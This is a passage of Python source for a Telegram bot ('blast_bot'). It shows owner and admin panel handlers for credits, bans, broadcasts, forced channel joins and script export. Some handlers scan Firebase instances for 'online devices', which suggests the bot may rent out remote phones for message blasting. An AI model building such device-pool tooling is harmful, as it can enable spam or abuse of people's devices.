        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid ID bhejo.", parse_mode="HTML")
        return
    if new_id in d.get("admins", []) or is_owner(new_id, d):
        await state.clear()
        await msg.answer(f"{em(EMOJI_WARNING, '⚠️')} Already admin/owner!", reply_markup=admins_menu_kb(d), parse_mode="HTML")
        return
    d["admins"].append(new_id)
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Admin Added!</b>\n<code>{new_id}</code>",
        reply_markup=admins_menu_kb(load()),
        parse_mode="HTML"
    )
    try:
        await msg.bot.send_message(new_id, f"{em(EMOJI_SHIELD, '🛡')} <b>Aapko Admin bana diya gaya!</b>\n/start karein.", parse_mode="HTML")
    except: pass

@R.callback_query(F.data.startswith("owner:admins:del:"))
async def owner_admins_del(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    del_id = int(cq.data.split("owner:admins:del:", 1)[1])
    if not is_owner(uid, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    if del_id in d.get("admins", []):
        d["admins"].remove(del_id)
        save(d)
        await cq.answer("🗑 Removed!")
    await cq.message.edit_text(
        f"{em(EMOJI_SHIELD, '🛡')} <b>Admins</b>\n\nTotal: <b>{len(d['admins'])}</b>",
        reply_markup=admins_menu_kb(d),
        parse_mode="HTML"
    )

@R.callback_query(F.data.in_({"owner:free:on", "owner:free:off"}))
async def owner_free_toggle(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    d["free_mode"] = (cq.data == "owner:free:on")
    save(d)
    d = load()
    mode = "🟢 FREE MODE ON" if d["free_mode"] else "🔴 Approval Required"
    await cq.answer(f"Done! {mode}", show_alert=True)
    try:
        await cq.message.edit_text(owner_panel_text(d), reply_markup=owner_kb(d), parse_mode="HTML")
    except TelegramBadRequest: pass

@R.callback_query(F.data.in_({"owner:users:list", "admin:users:list"}))
async def panel_users_list(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    prefix = "owner" if is_owner(uid, d) else "admin"
    if not is_admin(uid, d):
        await cq.answer("🚫 Access Denied!", show_alert=True)
        return
    text, markup = users_list_kb(d, prefix, 0)
    await cq.message.edit_text(text, reply_markup=markup, parse_mode="HTML")

@R.callback_query(F.data.regexp(r"^(owner|admin):users:pg:(\d+)$"))
async def panel_users_page(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    if not is_admin(uid, d):
        await cq.answer("🚫 Access Denied!", show_alert=True)
        return
    parts = cq.data.split(":")
    prefix = parts[0]
    page = int(parts[3])
    text, markup = users_list_kb(d, prefix, page)
    await cq.message.edit_text(text, reply_markup=markup, parse_mode="HTML")

def _user_detail_text_kb(d: dict, target_uid: int, page: int):
    udata = d["users"].get(str(target_uid), {})
    name = udata.get("name", "Unknown")
    credits = udata.get("credits", 0)
    uses = udata.get("uses", 0)
    is_banned = target_uid in d.get("banned", [])
    is_adm = target_uid in d.get("admins", [])
    role = "👑 Owner" if is_owner(target_uid, d) else ("🛡 Admin" if is_adm else "👤 User")
    text = (
        f"{em(EMOJI_STAR, '👤')} <b>User Detail</b>\n\n"
        f"🆔 ID: <code>{target_uid}</code>\n"
        f"📛 Name: <b>{esc(name)}</b>\n"
        f"🎭 Role: {role}\n"
        f"💰 Credits: <b>{credits}</b>\n"
        f"📤 Uses: <b>{uses}</b>\n"
        f"🚫 Banned: <b>{'Haan' if is_banned else 'Nahi'}</b>"
    )
    rows = [
        [btn("ᴀᴅᴅ ᴄʀᴇᴅɪᴛ", f"owner:user:cadd:{target_uid}:{page}", EMOJI_MONEY, "💰"),
         btn("ʀᴇᴍᴏᴠᴇ ᴄʀᴇᴅɪᴛ", f"owner:user:crem:{target_uid}:{page}", EMOJI_CROSS, "➖")],
        [btn("ᴄʜᴀᴛ (ᴅᴍ)", f"owner:user:chat:{target_uid}:{page}", EMOJI_BELL, "💬")],
    ]
    if is_owner(target_uid, d):
        pass  # never allow banning/demoting the real owner
    else:
        rows.append([
            btn("ᴜɴʙᴀɴ" if is_banned else "ʙᴀɴ", f"owner:user:ban_toggle:{target_uid}:{page}", EMOJI_CHECK if is_banned else EMOJI_CROSS, "✅" if is_banned else "🚫"),
            btn("ᴅᴇᴍᴏᴛᴇ" if is_adm else "ᴘʀᴏᴍᴏᴛᴇ", f"owner:user:promote_toggle:{target_uid}:{page}", EMOJI_SHIELD, "🛡")
        ])
    rows.append([btn("ʙᴀᴄᴋ", f"owner:users:pg:{page}", EMOJI_GEAR, "🔙")])
    return text, InlineKeyboardMarkup(inline_keyboard=rows)

@R.callback_query(F.data.regexp(r"^owner:user:view:(\d+):(\d+)$"))
async def owner_user_view(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    _, _, target_uid, page = cq.data.split(":")
    text, markup = _user_detail_text_kb(d, int(target_uid), int(page))
    await cq.message.edit_text(text, reply_markup=markup, parse_mode="HTML")

@R.callback_query(F.data.regexp(r"^owner:user:ban_toggle:(\d+):(\d+)$"))
async def owner_user_ban_toggle(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    _, _, target_uid, page = cq.data.split(":")
    target_uid = int(target_uid)
    banned = d.setdefault("banned", [])
    if target_uid in banned:
        banned.remove(target_uid)
        await cq.answer("✅ Unbanned!")
    else:
        banned.append(target_uid)
        await cq.answer("🚫 Banned!")
    save(d)
    text, markup = _user_detail_text_kb(d, target_uid, int(page))
    await cq.message.edit_text(text, reply_markup=markup, parse_mode="HTML")

@R.callback_query(F.data.regexp(r"^owner:user:promote_toggle:(\d+):(\d+)$"))
async def owner_user_promote_toggle(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    _, _, target_uid, page = cq.data.split(":")
    target_uid = int(target_uid)
    admins = d.setdefault("admins", [])
    if target_uid in admins:
        admins.remove(target_uid)
        await cq.answer("🔽 Demoted to User!")
    else:
        admins.append(target_uid)
        await cq.answer("🛡 Promoted to Admin!")
    save(d)
    text, markup = _user_detail_text_kb(d, target_uid, int(page))
    await cq.message.edit_text(text, reply_markup=markup, parse_mode="HTML")

@R.callback_query(F.data.regexp(r"^owner:user:cadd:(\d+):(\d+)$"))
async def owner_user_credit_add_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    _, _, target_uid, page = cq.data.split(":")
    await state.set_state(S.user_credit_add)
    await state.update_data(target_uid=target_uid, page=page)
    await cq.message.edit_text(
        f"{em(EMOJI_MONEY, '💰')} Kitne credits add karne hain user <code>{target_uid}</code> ko?",
        reply_markup=kb([(f"{sc('cancel')}", f"owner:user:view:{target_uid}:{page}")]), parse_mode="HTML")

@R.message(S.user_credit_add)
async def owner_user_credit_add_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear(); return
    sdata = await state.get_data()
    target_uid, page = sdata["target_uid"], sdata["page"]
    try:
        amt = int(msg.text.strip())
    except ValueError:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Number bhejo!", parse_mode="HTML")
        return
    ud = d["users"].setdefault(target_uid, {"name": "Unknown", "credits": 0, "uses": 0})
    ud["credits"] = ud.get("credits", 0) + amt
    save(d)
    await state.clear()
    text, markup = _user_detail_text_kb(d, int(target_uid), int(page))
    await msg.answer(f"{em(EMOJI_CHECK, '✅')} {amt} credits added!", parse_mode="HTML")
    await msg.answer(text, reply_markup=markup, parse_mode="HTML")

@R.callback_query(F.data.regexp(r"^owner:user:crem:(\d+):(\d+)$"))
async def owner_user_credit_rem_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    _, _, target_uid, page = cq.data.split(":")
    await state.set_state(S.user_credit_remove)
    await state.update_data(target_uid=target_uid, page=page)
    await cq.message.edit_text(
        f"{em(EMOJI_CROSS, '➖')} Kitne credits remove karne hain user <code>{target_uid}</code> se?",
        reply_markup=kb([(f"{sc('cancel')}", f"owner:user:view:{target_uid}:{page}")]), parse_mode="HTML")

@R.message(S.user_credit_remove)
async def owner_user_credit_rem_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear(); return
    sdata = await state.get_data()
    target_uid, page = sdata["target_uid"], sdata["page"]
    try:
        amt = int(msg.text.strip())
    except ValueError:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Number bhejo!", parse_mode="HTML")
        return
    ud = d["users"].setdefault(target_uid, {"name": "Unknown", "credits": 0, "uses": 0})
    ud["credits"] = max(0, ud.get("credits", 0) - amt)
    save(d)
    await state.clear()
    text, markup = _user_detail_text_kb(d, int(target_uid), int(page))
    await msg.answer(f"{em(EMOJI_CHECK, '✅')} {amt} credits removed!", parse_mode="HTML")
    await msg.answer(text, reply_markup=markup, parse_mode="HTML")

@R.callback_query(F.data.regexp(r"^owner:user:chat:(\d+):(\d+)$"))
async def owner_user_chat_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    _, _, target_uid, page = cq.data.split(":")
    await state.set_state(S.user_chat_msg)
    await state.update_data(target_uid=target_uid, page=page)
    await cq.message.edit_text(
        f"{em(EMOJI_BELL, '💬')} User <code>{target_uid}</code> ko kya message bhejna hai? (Ek-tarफa DM — reply yahan nahi aayega)",
        reply_markup=kb([(f"{sc('cancel')}", f"owner:user:view:{target_uid}:{page}")]), parse_mode="HTML")

@R.message(S.user_chat_msg)
async def owner_user_chat_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear(); return
    sdata = await state.get_data()
    target_uid, page = sdata["target_uid"], sdata["page"]
    try:
        await msg.bot.send_message(
            int(target_uid),
            f"{em(EMOJI_BELL, '📩')} <b>Message from Owner:</b>\n\n{esc(msg.text)}",
            parse_mode="HTML")
        await msg.answer(f"{em(EMOJI_CHECK, '✅')} Message sent!", parse_mode="HTML")
    except Exception as e:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Failed: <code>{esc(str(e)[:100])}</code>", parse_mode="HTML")
    await state.clear()
    text, markup = _user_detail_text_kb(d, int(target_uid), int(page))
    await msg.answer(text, reply_markup=markup, parse_mode="HTML")

@R.callback_query(F.data == "owner:credit_control")
async def owner_credit_control_menu(cq: CallbackQuery, state: FSMContext):
    """Groups the 4 existing credit actions (single add/remove, all add/remove)
    under one menu — all 4 handlers already existed and are reused as-is."""
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await cq.message.edit_text(
        f"{em(EMOJI_MONEY, '💳')} <b>Credit Control</b>\n\n"
        f"Kisi EK user ko credit add/remove karo, ya SABKO ek saath.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("ᴀᴅᴅ (1 ᴜsᴇʀ)", "owner:credits:add", EMOJI_MONEY, "💰"), btn("ʀᴇᴍᴏᴠᴇ (1 ᴜsᴇʀ)", "owner:credits:deduct", EMOJI_CROSS, "➖")],
            [btn("ᴀᴅᴅ (ᴀʟʟ ᴜsᴇʀs)", "owner:add_all_credits", EMOJI_MONEY, "💰"), btn("ʀᴇᴍᴏᴠᴇ (ᴀʟʟ ᴜsᴇʀs)", "owner:deduct_all_credits", EMOJI_CROSS, "➖")],
            [btn("ʙᴀᴄᴋ", "owner:home", EMOJI_GEAR, "🔙")]
        ]),
        parse_mode="HTML"
    )

@R.callback_query(F.data.in_({"owner:ban", "admin:ban"}))
async def panel_ban_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_admin(cq.from_user.id, d):
        await cq.answer("🚫 Access Denied!", show_alert=True)
        return
    await state.set_state(S.ban_user)
    back = "owner:home" if is_owner(cq.from_user.id, d) else "admin:home"
    await cq.message.edit_text(
        f"{em(EMOJI_CROSS, '🚫')} <b>Ban User</b>\n\nUser ka Telegram ID bhejo:",
        reply_markup=kb([(f"{sc('cancel')}", back)]),
        parse_mode="HTML"
    )

@R.message(S.ban_user)
async def panel_ban_done(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    if not is_admin(uid, d):
        await state.clear()
        return
    try:
        ban_id = int(msg.text.strip())
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid ID bhejo.", parse_mode="HTML")
        return
    if is_owner(ban_id, d) or is_admin(ban_id, d):
        await state.clear()
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Admin/Owner ko ban nahi kar sakte!", parse_mode="HTML")
        return
    if ban_id not in d.get("banned", []):
        d.setdefault("banned", []).append(ban_id)
        save(d)
    await state.clear()
    back_kb = owner_kb(d) if is_owner(uid, d) else admin_kb(d)
    await msg.answer(
        f"{em(EMOJI_CROSS, '🚫')} <b>Ban ho gaya!</b>\n<code>{ban_id}</code>",
        reply_markup=back_kb,
        parse_mode="HTML"
    )
    try:
        await msg.bot.send_message(ban_id, f"{em(EMOJI_CROSS, '🚫')} Aapko ban kar diya gaya. Admin se contact karein.", parse_mode="HTML")
    except: pass

@R.callback_query(F.data.in_({"owner:unban:menu", "admin:unban:menu"}))
async def panel_unban_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_admin(cq.from_user.id, d):
        await cq.answer("🚫 Access Denied!", show_alert=True)
        return
    banned = d.get("banned", [])
    if not banned:
        await cq.answer("✅ Koi banned nahi!", show_alert=True)
        return
    prefix = "owner" if is_owner(cq.from_user.id, d) else "admin"
    await cq.message.edit_text(
        f"{em(EMOJI_CHECK, '🔓')} <b>Unban User</b>\n\nBanned: <b>{len(banned)}</b>",
        reply_markup=unban_menu_kb(d, prefix),
        parse_mode="HTML"
    )

@R.callback_query(F.data.regexp(r"^(owner|admin):unban:do:(\d+)$"))
async def panel_unban_do(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    if not is_admin(uid, d):
        await cq.answer("🚫 Access Denied!", show_alert=True)
        return
    ban_id = int(cq.data.split(":")[-1])
    if ban_id in d.get("banned", []):
        d["banned"].remove(ban_id)
        save(d)
    await cq.answer(f"✅ {ban_id} unban ho gaya!", show_alert=True)
    back_text = owner_panel_text(d) if is_owner(uid, d) else admin_panel_text(d)
    back_kb = owner_kb(d) if is_owner(uid, d) else admin_kb(d)
    await cq.message.edit_text(back_text, reply_markup=back_kb, parse_mode="HTML")
    try:
        await cq.bot.send_message(ban_id, f"{em(EMOJI_CHECK, '✅')} Aapka ban hata diya gaya. /start karein.", parse_mode="HTML")
    except: pass

@R.callback_query(F.data.in_({"owner:broadcast", "admin:broadcast"}))
async def panel_broadcast_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_admin(cq.from_user.id, d):
        await cq.answer("🚫 Access Denied!", show_alert=True)
        return
    await state.set_state(S.broadcast)
    back = "owner:home" if is_owner(cq.from_user.id, d) else "admin:home"
    await cq.message.edit_text(
        f"{em(EMOJI_BELL, '📢')} <b>Broadcast</b>\n\nJo message bhejni hai woh type karo:",
        reply_markup=kb([(f"{sc('cancel')}", back)]),
        parse_mode="HTML"
    )

@R.message(S.broadcast)
async def panel_broadcast_do(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    if not is_admin(uid, d):
        await state.clear()
        return
    await state.clear()
    users = d.get("users", {})
    wait = await msg.answer(f"{em(EMOJI_BELL, '📤')} Broadcasting to <b>{len(users)}</b> users...", parse_mode="HTML")
    ok = 0
    fail = 0
    for uid_str in users:
        try:
            target = int(uid_str)
            if msg.text:
                bcast_text = f"{em(EMOJI_BELL, '📢')} <b>Broadcast</b>\n\n{msg.text}"
                await msg.bot.send_message(target, bcast_text, parse_mode="HTML")
            else:
                await msg.copy_to(target)
            ok += 1
        except Exception:
            fail += 1
        await asyncio.sleep(0.05)
    await wait.delete()
    back_kb = owner_kb(d) if is_owner(uid, d) else admin_kb(d)
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Broadcast Done!</b>\n\n{em(EMOJI_CHECK, '✅')} Delivered: <b>{ok}</b>\n{em(EMOJI_CROSS, '❌')} Failed: <b>{fail}</b>",
        reply_markup=back_kb,
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:export_script")
async def owner_export_script(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await cq.answer("📤 Exporting...")
    try:
        script_path = os.path.abspath(__file__)
        if not os.path.exists(script_path):
            script_path = _DATA_FILE.replace(".json", ".py")
            if not os.path.exists(script_path):
                script_path = "blast_bot_v3.2_premium.py"
        await cq.message.reply_document(
            document=FSInputFile(script_path),
            caption=f"{em(EMOJI_GEAR, '📤')} <b>Script Export</b> — <i>{_VERSION}</i>",
            parse_mode="HTML"
        )
    except Exception as e:
        await cq.answer(f"❌ Export failed: {str(e)[:40]}", show_alert=True)

@R.callback_query(F.data.in_({"admin:home", "admin:refresh"}))
async def admin_home(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    d = load()
    if not is_admin(cq.from_user.id, d):
        await cq.answer("🚫 Admin Only!", show_alert=True)
        return
    if cq.data == "admin:refresh" and d.get("firebases"):
        progress_msg = await cq.message.answer(f"{em(EMOJI_GEAR, '🔄')} <b>Starting scan...</b>", parse_mode="HTML")
        progress_cb = make_scan_progress_editor(progress_msg, "Refreshing")
        await get_all_online_devices(d, progress_cb=progress_cb)
        try:
            await progress_msg.delete()
        except Exception:
            pass
        d = load()
    try:
        await cq.message.edit_text(admin_panel_text(d), reply_markup=admin_kb(d), parse_mode="HTML")
        LIVE_PANEL_MESSAGES[cq.from_user.id] = cq.message.message_id
    except TelegramBadRequest: pass

@R.callback_query(F.data == "admin:stats")
async def admin_stats_cb(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    d = load()
    if not is_admin(cq.from_user.id, d):
        await cq.answer("🚫 Admin Only!", show_alert=True)
        return
    await cq.answer("⏳ Fetching...")

    current_fb_ids = {fb["id"] for fb in d.get("firebases", [])}
    global CACHED_DEVICES, FB_DEVICE_COUNTS
    CACHED_DEVICES = [dev for dev in CACHED_DEVICES if dev.get("fb_id") in current_fb_ids]
    stale = [k for k in FB_DEVICE_COUNTS if k not in current_fb_ids]
    for k in stale:
        FB_DEVICE_COUNTS.pop(k, None)

    devices = get_cached_devices()
    if not devices:
        devices = await get_all_online_devices(d)

    stats_text = api_stats_text(d)
    dev_lines = [f"\n{em(EMOJI_CHECK, '🟢')} <b>Online Devices ({len(devices)})</b>\n"]
    if not devices:
        dev_lines.append(f"  {em(EMOJI_WARNING, '😴')} Koi device online nahi")
    for dv in devices:
        dev_lines.append(f"  {em(EMOJI_PHONE, '📱')} <b>{dv['dev_name'][:20]}</b> — {em(EMOJI_FIRE, '🔥')} {dv['fb_label'][:20]}")
    full = stats_text + "\n" + "\n".join(dev_lines)

    if len(full) > 4000:
        full = full[:3990] + "\n<i>...truncated</i>"

    await cq.message.edit_text(
        full,
        reply_markup=kb([
            (f"{sc('refresh')}", "admin:stats"),
            (f"{sc('back')}", "admin:home")
        ]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:fj:menu")
async def owner_fj_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    fj = d.get("force_join", {})
    channels = fj.get("channels", [])
    status = f"{em(EMOJI_CHECK, '🟢')} ON" if fj.get("enabled") else f"{em(EMOJI_CROSS, '🔴')} OFF"

    text = f"{em(EMOJI_BELL, '🔗')} <b>Force Join Settings</b>\n\nStatus: {status}\nChannels: <b>{len(channels)}</b>\n\n"
    for ch in channels:
        req = f"{em(EMOJI_CHECK, '✅')} Required" if ch.get("required", True) else f"{em(EMOJI_CROSS, '❌')} Optional"
        text += f"• {ch.get('title', 'Channel')} (<code>{ch['id']}</code>)\n  {req} | {ch['link']}\n\n"

    has_custom = f"{em(EMOJI_CHECK, '✅')} sᴇᴛ" if fj.get("text") or fj.get("media") else f"{em(EMOJI_WARNING, '⚠️')} ᴅᴇғᴀᴜʟᴛ"
    text += f"{em(EMOJI_GEAR, '📝')} Custom Msg: {has_custom}\n"

    rows = [
        [btn("ᴀᴅᴅ ᴄʜᴀɴɴᴇʟ", "owner:fj:add", EMOJI_CHECK, "➕")],
        [btn("ʀᴇᴍᴏᴠᴇ ᴄʜᴀɴɴᴇʟ", "owner:fj:remove", EMOJI_CROSS, "🗑")],
        [btn("ᴇᴅɪᴛ ᴛᴇxᴛ", "owner:fj:text", EMOJI_GEAR, "✏️"), btn("sᴇᴛ ᴍᴇᴅɪᴀ", "owner:fj:media", EMOJI_FIRE, "🖼")],
        [btn("ᴄʟᴇᴀʀ", "owner:fj:clear", EMOJI_CROSS, "🗑"), btn("ᴘʀᴇᴠɪᴇᴡ", "owner:fj:preview", EMOJI_STAR, "👁")],
        [cbtn(
            font_bold_smallcaps(f"🟢 {premium('enable')}" if not fj.get("enabled") else f"🔴 {premium('disable')}"),
            "owner:fj:toggle",
            color="danger" if fj.get("enabled") else "success"
        )],
        [btn("ʙᴀᴄᴋ", "owner:home", EMOJI_GEAR, "🔙")]
    ]
    await cq.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")

@R.callback_query(F.data == "owner:fj:text")
async def owner_fj_text_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.fj_text)
    await cq.message.edit_text(
        f"{em(EMOJI_GEAR, '✏️')} <b>{sc('edit force join message')}</b>\n\n"
        f"Naya message text bhejo (HTML allowed):",
        reply_markup=kb([(f"{sc('cancel')}", "owner:fj:menu")]),
        parse_mode="HTML"
    )

@R.message(S.fj_text)
async def owner_fj_text_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return
    d.setdefault("force_join", {})["text"] = msg.text
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Force Join text updated!</b>",
        reply_markup=kb([(f"{sc('back')}", "owner:fj:menu")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:fj:media")
async def owner_fj_media_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.fj_media)
    await cq.message.edit_text(
        f"{em(EMOJI_FIRE, '🖼')} <b>{sc('set force join media')}</b>\n\n"
        f"Photo/Video/GIF bhejo jo force-join message ke sath dikhega:",
        reply_markup=kb([(f"{sc('cancel')}", "owner:fj:menu")]),
        parse_mode="HTML"
    )

@R.message(S.fj_media)
async def owner_fj_media_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return
    file_id, media_type = None, None
    if msg.photo:
        file_id, media_type = msg.photo[-1].file_id, "photo"
    elif msg.video:
        file_id, media_type = msg.video.file_id, "video"
    elif msg.animation:
        file_id, media_type = msg.animation.file_id, "animation"
    if not file_id:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid photo/video/gif bhejo.", parse_mode="HTML")
        return
    d.setdefault("force_join", {})["media"] = file_id
    d["force_join"]["media_type"] = media_type
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Force Join media updated!</b>",
        reply_markup=kb([(f"{sc('back')}", "owner:fj:menu")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:fj:clear")
async def owner_fj_clear(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    d.setdefault("force_join", {})["text"] = None
    d["force_join"]["media"] = None
    d["force_join"]["media_type"] = None
    save(d)
    await cq.answer("✅ Cleared! Default message restore ho gaya.", show_alert=True)
    await owner_fj_menu(cq, state)

@R.callback_query(F.data == "owner:fj:preview")
async def owner_fj_preview(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    fj = d.get("force_join", {})
    sample_missing = fj.get("channels", []) or [{"title": "Sample Channel", "link": "https://t.me/example"}]
    preview_text = force_join_text(sample_missing, d)
    try:
        if fj.get("media") and fj.get("media_type") == "photo":
            await cq.message.answer_photo(fj["media"], caption=preview_text, parse_mode="HTML")
        elif fj.get("media") and fj.get("media_type") == "video":
            await cq.message.answer_video(fj["media"], caption=preview_text, parse_mode="HTML")
        elif fj.get("media") and fj.get("media_type") == "animation":
            await cq.message.answer_animation(fj["media"], caption=preview_text, parse_mode="HTML")
        else:
            await cq.message.answer(preview_text, parse_mode="HTML", disable_web_page_preview=True)
    except Exception as e:
        await cq.answer(f"❌ Preview failed: {str(e)[:50]}", show_alert=True)
        return
    await cq.answer()

@R.callback_query(F.data == "owner:fj:add")
async def owner_fj_add_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.fj_add_channel)
    await cq.message.edit_text(
        f"{em(EMOJI_BELL, '🔗')} <b>Add Force Join Channel</b>\n\n"
        f"{sc('step 1/2')}: Channel/Group ka Telegram ID bhejo:\n"
        f"<i>Example: -1001234567890</i>\n\n"
        f"<b>Note:</b> Bot ko us channel/group mein admin hona chahiye.",
        reply_markup=kb([(f"{sc('cancel')}", "owner:fj:menu")]),
        parse_mode="HTML"
    )

@R.message(S.fj_add_channel)
async def owner_fj_add_channel(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return
    try:
        ch_id = int(msg.text.strip())
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid channel ID bhejo (numbers only, e.g. -100xxx).", parse_mode="HTML")
        return
    await state.update_data(fj_channel_id=ch_id)
    await state.set_state(S.fj_add_link)
    await msg.answer(
        f"{em(EMOJI_BELL, '🔗')} <b>{sc('step 2/2')}</b>\n\n"
        f"Channel/Group ka invite link bhejo:\n"
        f"<i>Example: https://t.me/+AbCdEfGhIjK</i>",
        reply_markup=kb([(f"{sc('cancel')}", "owner:fj:menu")]),
        parse_mode="HTML"
    )

@R.message(S.fj_add_link)
async def owner_fj_add_link(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return
    link = msg.text.strip()
    if not link.startswith("http"):
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid link bhejo (https:// se start hona chahiye).", parse_mode="HTML")
        return

    fsmd = await state.get_data()
    ch_id = str(fsmd.get("fj_channel_id"))

    try:
        chat = await msg.bot.get_chat(int(ch_id))
        title = chat.title or "Channel"
    except:
        title = "Channel"

    channels = d.setdefault("force_join", {}).setdefault("channels", [])
    channels = [c for c in channels if str(c["id"]) != ch_id]
    channels.append({"id": ch_id, "link": link, "title": title, "required": True})
    d["force_join"]["channels"] = channels
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Channel Added!</b>\n\n{em(EMOJI_BELL, '📢')} {title}\n{em(EMOJI_GEAR, '🔗')} {link}",
        reply_markup=kb([(f"{sc('back')}", "owner:fj:menu")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:fj:remove")
async def owner_fj_remove_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    channels = d.get("force_join", {}).get("channels", [])
    if not channels:
        await cq.answer("❌ Koi channel nahi hai!", show_alert=True)
        return

    rows = []
    for ch in channels:
        rows.append([btn(f"{ch.get('title', 'Channel')[:25]}", f"owner:fj:del:{ch['id']}", EMOJI_CROSS, "🗑")])
    rows.append([btn("ʙᴀᴄᴋ", "owner:fj:menu", EMOJI_GEAR, "🔙")])

    await cq.message.edit_text(
        f"{em(EMOJI_CROSS, '🗑')} <b>Remove Channel</b>\n\nKaunsa channel hataana hai?",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
        parse_mode="HTML"
    )

@R.callback_query(F.data.startswith("owner:fj:del:"))
async def owner_fj_del(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    ch_id = cq.data.split("owner:fj:del:", 1)[1]
    channels = d.get("force_join", {}).get("channels", [])
    d["force_join"]["channels"] = [c for c in channels if str(c["id"]) != ch_id]
    save(d)
    await cq.answer("🗑 Channel removed!")
    await owner_fj_menu(cq, state)

@R.callback_query(F.data == "owner:fj:toggle")
async def owner_fj_toggle(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    fj = d.setdefault("force_join", {})
    fj["enabled"] = not fj.get("enabled", False)
    save(d)
    status = "ENABLED" if fj["enabled"] else "DISABLED"
    await cq.answer(f"Force Join {status}!", show_alert=True)
    await owner_fj_menu(cq, state)

@R.callback_query(F.data == "owner:pricing:menu")
